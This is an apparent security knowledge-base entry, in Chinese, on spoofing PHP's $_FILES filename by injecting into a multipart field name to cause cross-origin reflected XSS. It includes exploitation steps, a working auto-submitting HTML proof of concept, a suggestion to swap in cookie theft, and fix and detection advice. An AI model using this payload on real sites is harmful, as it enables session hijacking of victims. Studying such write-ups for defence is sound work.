---
id: web-generic-xss-multipart-field-name-injection-files-name-xss
title: PHP multipart 字段 name 注入伪造 $_FILES 文件名：文本域 name 里追加 name=fileToUpload; filename="<img onerror>.jpg"，不真正上传文件也能让上传回显页打出跨域反射 XSS
type: scenario
domain: web
path: web/generic/xss
technique: php-multipart-field-name-injection-files-name-spoof-xss
tags:
- xss
- php
- file-upload
- multipart
- content-disposition
- files-name-spoof
- reflected-xss
- cross-origin-form
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:52+08:00'
  notes: 已对照原文核对：文本域 name 注入 name=fileToUpload; filename=<img onerror>.jpg、PHP 仍填入 $_FILES、未带 submit 跳过 getimagesize、扩展名 jpg 通过白名单均与原文一致；input 仅 IE8 与 textarea 的浏览器差异已注明
url: /docs/web/generic/xss/web-generic-xss-multipart-field-name-injection-files-name-xss/
draft: false
kb_aliases:
- PHP $_FILES name 伪造
- 表单字段 name 注入 filename
- 假文件上传 XSS
- textarea name 注入
- multipart name 注入
- $_FILES 文件名反射 XSS
- 跨域表单上传 XSS
---

## 一句话结论

PHP 上传处理页把 `$_FILES['fileToUpload']['name']`（原始文件名）未编码回显时，攻击者不必真的上传文件：在跨域 HTML 表单里放一个普通 `<textarea>`（或 `<input>`），用 JS 把它的 `name` 属性改成 `x"; name=fileToUpload; filename="<img src=1 onerror=alert(document.domain)>.jpg"`，浏览器拼出的 multipart `Content-Disposition` 变成 `name="x"; name=fileToUpload; filename="<img ...>.jpg"`（该 part 没有 `Content-Type`），PHP 解析器仍把 `filename` 的值填进 `$_FILES['fileToUpload']['name']`，随后上传页把它回显成 HTML，在目标域触发 `<img onerror>` 反射型 XSS。

## 原理

- **回显点**：上传处理脚本通过扩展名白名单检查后，走 else 分支把 `basename($_FILES['fileToUpload']['name'])` 直接拼进输出（`echo "The file ". basename($_FILES["fileToUpload"]["name"]). " has been uploaded."`），没有 `htmlspecialchars`。
- **无需真实上传**：真正的 `<input type=file>` 只能提交受害者本机文件、内容不可控；这里改用普通文本域，把字段的 `name` 属性构造成 `x"; name=fileToUpload; filename="<payload>.jpg"`，浏览器生成 multipart part 时 `Content-Disposition` 头就带入这些参数。
- **PHP 的解析行为**：这个 part 没有 `Content-Type: ...` 头（文本域不会产生），但 PHP 的 multipart 解析只要在 `Content-Disposition` 里看到 `filename` 并把后出现的 `name` 认作字段名，仍把它归入 `$_FILES`，`$_FILES['fileToUpload']['name']` 即攻击者写入的 `filename` 值。
- **为什么能跨域自动提交**：攻击者页面放 `<form action="http://target/upload.php" method="POST" enctype="multipart/form-data">`，JS 设好字段 `name`/`value` 后 `form.submit()`；请求跨域发出，响应在目标源渲染，`<img ... onerror>` 在目标域执行（`document.domain` 为目标域）。
- **前置检查为何不挡**：示例源码里 `getimagesize($_FILES["fileToUpload"]["tmp_name"])` 只在 `isset($_POST["submit"])` 时执行，伪造表单不带 `submit` 字段所以不触发；`$target_file = "uploads/".basename($_FILES["fileToUpload"]["name"])` 的 `file_exists` 为假；`$imageFileType = pathinfo($target_file, PATHINFO_EXTENSION)` 取到 `jpg` → 白名单通过。
- **浏览器差异（原文）**：作者称 `<input>` 只有 IE8 能把双引号原样留在字段名里，之后的版本会对双引号做 URL 编码；原文 PoC 改用 `<textarea>`（按原文说法 input 仅 IE8 可行）。能否成立取决于浏览器对 name 属性中 `"` 的编码行为。

## 触发条件

- PHP 站点有上传接口，把 `$_FILES[<字段>]['name']`（或上传后原始文件名）未做 HTML 编码地回显到响应。
- 回显点在目标域 HTML 页面中（响应未被 `Content-Disposition: attachment` / `text/plain` 等挡住渲染）。
- 受害者浏览器不会把表单字段 name 里的 `"` 做 URL 编码（原文 PoC 用 textarea 写法；input 仅 IE8 可行，之后的版本会 URL 编码）。
- 服务端用 PHP 的 multipart/`$_FILES` 解析，且扩展名检查只看 filename 的扩展名（`.jpg` 即通过）。

## 利用步骤

1. 找到上传/预览接口，确认其响应回显 `$_FILES[...]['name']` 且没有 HTML 编码。
2. 在攻击者页面构造跨域 `multipart/form-data` 表单，action 指向该接口。
3. 放一个文本域（`<textarea>`，或按目标浏览器选 `<input>`），JS 把它的 `name` 设为 `x"; name=<字段名>; filename="<img src=1 onerror=alert(document.domain)>.jpg"`，value 设为任意文本。
4. `form.submit()`，响应在目标域渲染，`<img>` 加载失败触发 `onerror`。
5. 把 payload 换成窃取 Cookie / 同源请求的脚本，把页面链接发给受害者。

## PoC

```html
<html>
<body>
    <form id="xss" action="http://target.example/upload.php" method="POST" enctype="multipart/form-data">
      <textarea type="text" id="vulnerable"></textarea>
    </form>
<script>
 var tarfile = "test";
 var vuln = document.getElementById('vulnerable');
 vuln.name = "x\"; name=fileToUpload; filename=\"<img src=1 onerror=alert(document.domain)>.jpg";
 vuln.value = (tarfile);
 document.getElementById("xss").submit();
</script>
</body>
</html>
```

浏览器发出的 part 头部形如：

```text
Content-Disposition: form-data; name="x"; name=fileToUpload; filename="<img src=1 onerror=alert(document.domain)>.jpg"

test
```

- 服务端 `$_FILES['fileToUpload']['name']` = `<img src=1 onerror=alert(document.domain)>.jpg`；响应里 `The file <img src=1 onerror=alert(document.domain)>.jpg has been uploaded.` 在目标域被渲染，`alert(document.domain)` 执行。
- 目标字段名不是 `fileToUpload` 时替换 `name=` 后的名字；扩展名换目标白名单里的后缀（`.gif`/`.png` 等）。

## 变体与关联

- 变体：`name=` 与 `filename=` 的先后、大小写按 PHP 解析器实测调整；把 `value` 当成 part 内容，也能把可控文本送进 `$_FILES[...]['tmp_name']`（若代码接下来用 tmp_name 读内容/查大小）。
- 相关：`[[web-generic-xss-upload-filename-stored]]`（真实上传后文件名被回显的存储型 XSS）、`[[web-generic-xss-microstrategy-uploadfile-task-content-xss]]`（同样是文本字段伪装上传，但利用的是回显内容而非字段名注入）。
- 边界：浏览器对 name 中 `"` 做 URL 编码、或服务端用 `htmlspecialchars` 输出文件名时失效；PHP 解析器对重复 `name` 参数取哪个值的细节以实测为准。

## 检测与防御

- 修复：输出文件名用 `htmlspecialchars($name, ENT_QUOTES, 'UTF-8')`；响应加 `X-Content-Type-Options: nosniff`。
- 服务端校验不能只看 `$_FILES['name']`：用 `is_uploaded_file` / `move_uploaded_file` 判断是否真有上传。
- 检测：multipart 请求的 `Content-Disposition` 出现多个 `name=`、或 name 值中含引号/分号/`filename=`；上传接口响应中出现 `<img`/`<script` 标签；跨域 `form.submit` 到上传端点的异常 Referer。
